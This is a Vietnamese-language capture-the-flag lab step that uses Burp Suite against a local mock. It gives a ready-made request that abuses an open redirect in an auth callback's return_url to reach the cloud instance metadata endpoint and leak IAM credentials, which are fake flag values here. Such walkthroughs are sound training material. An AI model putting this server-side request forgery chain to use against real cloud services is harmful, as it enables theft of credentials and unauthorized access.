# CP6 - Leak Fake Credential Bang Burp Suite

## Muc Tieu

Dung role discovery flag tu CP5 lam path cho credential endpoint, sau do leak JSON credential gia.

Target:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/FLAG{imds_role_discovery_via_redirect_state}
```

Credential flag nam trong field:

```json
"SecretAccessKey": "FLAG{imds_secret_access_key_leaked}"
```

## Target Da Chuan Bi

Base64url cua credential endpoint:

```text
aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy9GTEFHe2ltZHNfcm9sZV9kaXNjb3ZlcnlfdmlhX3JlZGlyZWN0X3N0YXRlfQ
```

Dung base64url de giu nguyen y nghia cua ky tu `{}` trong target URL.

## Thuc Hien Tren Burp

Dan request sau vao Repeater va bam Send:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy9GTEFHe2ltZHNfcm9sZV9kaXNjb3ZlcnlfdmlhX3JlZGlyZWN0X3N0YXRlfQ%26stopAt%3D7 HTTP/1.1
Host: localhost:5003
Connection: close

```

## Ket Qua Mong Doi

Response diagnostic chain co credential JSON:

```json
{
  "AccessKeyId": "ec2datasynckey",
  "SecretAccessKey": "FLAG{imds_secret_access_key_leaked}",
  "Token": "FakeSessionToken"
}
```

Trong Burp, dung Search trong response de tim:

```text
SecretAccessKey
FLAG{imds_secret_access_key_leaked}
```

## Loi Thuong Gap

Neu request toi path khong co dau `{}` hoac target bi encode sai, IMDS mock se tra `404`.

Nen dung request da encode san trong file nay. Neu tu sua request trong Burp, hay sua o dang decoded truoc, sau do URL-encode lai gia tri `return_url`.

## Y Nghia

Day la buoc chuyen tu role discovery sang credential leak. Sau CP6, attacker co cap credential gia de truy cap fake object storage trong CP7.
